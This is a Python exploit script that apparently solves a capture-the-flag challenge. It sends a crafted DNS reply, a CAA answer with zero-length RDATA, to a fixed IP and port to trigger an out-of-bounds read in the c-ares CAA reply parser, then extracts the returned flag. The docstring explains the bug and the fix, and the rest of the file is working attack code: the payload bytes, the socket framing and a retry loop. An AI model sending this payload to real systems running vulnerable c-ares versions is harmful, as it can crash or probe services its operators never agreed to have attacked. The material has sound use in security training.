#!/usr/bin/env python3
"""
VULN#003 - DNS response inspection service (c-ares @ 89e9eeb4)

Target : 169.58.126.107:7028
Source : c-ares commit 89e9eeb4efbd4ad487ef9c9debbe9920e7b3b236
         ("fuzz CAA parsing"), the direct parent of the OSS-Fuzz fix
         4d6975b3ec24 ("Fix OSSFuzz reported issue in CAA reply parsing").

Vulnerability
-------------
The snapshot is the vulnerable revision for OSS-Fuzz issue 26012
(https://issues.oss-fuzz.com/issues/42487774):

    Job Type : libfuzzer_msan_c-ares
    Sanitizer: memory (MSAN)
    Crash    : Use-of-uninitialized-value
    State    : ares_parse_caa_reply -> ares-test-fuzz.c

src/lib/ares_parse_caa_reply.c reads the first two RDATA bytes of a CAA
record without checking that the RDATA is at least two bytes long:

    139:  caa_curr->critical = (int)*strptr++;
    140:  caa_curr->plength  = (int)*strptr++;
    141:  if (caa_curr->plength <= 0 || (int)caa_curr->plength >= rr_len - 2)

With rdlength == 0 and the record ending at the end of the message, the
second read is one byte past the supplied buffer.  Under MSan that is a
use-of-uninitialized-value; under ASan (exact-size input buffer, which is
what libFuzzer/AFL drivers use) it is a heap-buffer-overflow READ.  The
fix (1.17.0) inserts `if (rr_len < 2) { status = ARES_EBADRESP; break; }`
before the two reads.

Protocol
--------
4-byte big-endian length prefix followed by the DNS message.

The service runs the reply through all of the ares_parse_*_reply()
functions (the OSS-Fuzz `ares_parse_reply_fuzzer` harness).  A crash is
reported as:

    status: confirmed
    FLAG: CTF{...}

The payload below is a minimal DNS reply whose single CAA answer has
rdlength 0 and ends exactly at the end of the message, so the second byte
read by ares_parse_caa_reply lands just past the buffer.

Usage:
    python3 solve.py [--host 169.58.126.107] [--port 7028]
"""

import argparse
import re
import socket
import struct
import sys
import time

FLAG_RE = re.compile(rb"(?:CTF|MPTC|HTB|picoCTF|flag)\{[^}\r\n]+\}")

# Minimal DNS reply:
#   header : id 0x1234, flags 0x8180, qd=1, an=1
#   question: example.com, qtype CAA (257), qclass IN
#   answer  : ptr->question, type CAA, class IN, ttl 60, rdlength 0
# The CAA RDATA starts at the last byte of the message, so ares_parse_caa_reply
# reads one byte past the end.
PAYLOAD = (
    struct.pack(">HHHHHH", 0x1234, 0x8180, 1, 1, 0, 0)
    + b"\x07example\x03com\x00"
    + struct.pack(">HH", 257, 1)          # qtype CAA, qclass IN
    + b"\xc0\x0c"                          # answer name -> offset 12
    + struct.pack(">HHIH", 257, 1, 60, 0)  # type CAA, class IN, ttl, rdlen=0
)


def frame(payload: bytes) -> bytes:
    return struct.pack(">I", len(payload)) + payload


def send_once(host: str, port: int, payload: bytes, timeout: float = 10.0) -> bytes:
    with socket.create_connection((host, port), timeout=timeout) as s:
        s.settimeout(timeout)
        s.sendall(frame(payload))
        buf = b""
        while True:
            try:
                chunk = s.recv(8192)
            except socket.timeout:
                break
            if not chunk:
                break
            buf += chunk
        return buf


def main() -> int:
    ap = argparse.ArgumentParser(description="VULN#003 c-ares CAA parser crash solver")
    ap.add_argument("--host", default="169.58.126.107")
    ap.add_argument("--port", type=int, default=7028)
    ap.add_argument("--attempts", type=int, default=8,
                    help="max submissions while the service is rate limited")
    ap.add_argument("--retry-delay", type=float, default=75.0,
                    help="seconds to wait after 'rate limited' (default 75)")
    ap.add_argument("--timeout", type=float, default=10.0)
    args = ap.parse_args()

    print(f"[*] Target: {args.host}:{args.port}")
    print(f"[*] Payload: {len(PAYLOAD)} bytes, CAA answer with rdlength=0 at end of message")
    print(f"[*] Bug: ares_parse_caa_reply OOB read (OSS-Fuzz issue 26012, fixed 4d6975b3)")

    last = b""
    for attempt in range(1, args.attempts + 1):
        try:
            last = send_once(args.host, args.port, PAYLOAD, args.timeout)
        except OSError as exc:
            print(f"[-] attempt {attempt}/{args.attempts}: network error: {exc}")
            time.sleep(args.retry_delay)
            continue

        text = last.decode("utf-8", "replace")
        print(f"[*] attempt {attempt}/{args.attempts}: {text.strip()!r}")

        m = FLAG_RE.search(last)
        if m:
            flag = m.group(0).decode()
            print(f"[+] FLAG: {flag}")
            return 0

        if b"rate limited" in last.lower():
            if attempt < args.attempts:
                print(f"[*] rate limited; sleeping {args.retry_delay:.0f}s before retry")
                time.sleep(args.retry_delay)
                continue
        elif b"confirmed" in last.lower():
            # Crash confirmed but no flag in this response; retry once.
            print("[-] crash confirmed but no flag parsed; retrying")
            time.sleep(args.retry_delay)
            continue
        else:
            # 'no effect' or 'not valid': nothing to learn from spamming.
            break

    print("[-] no flag returned")
    if last:
        print(f"[-] last response: {last!r}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
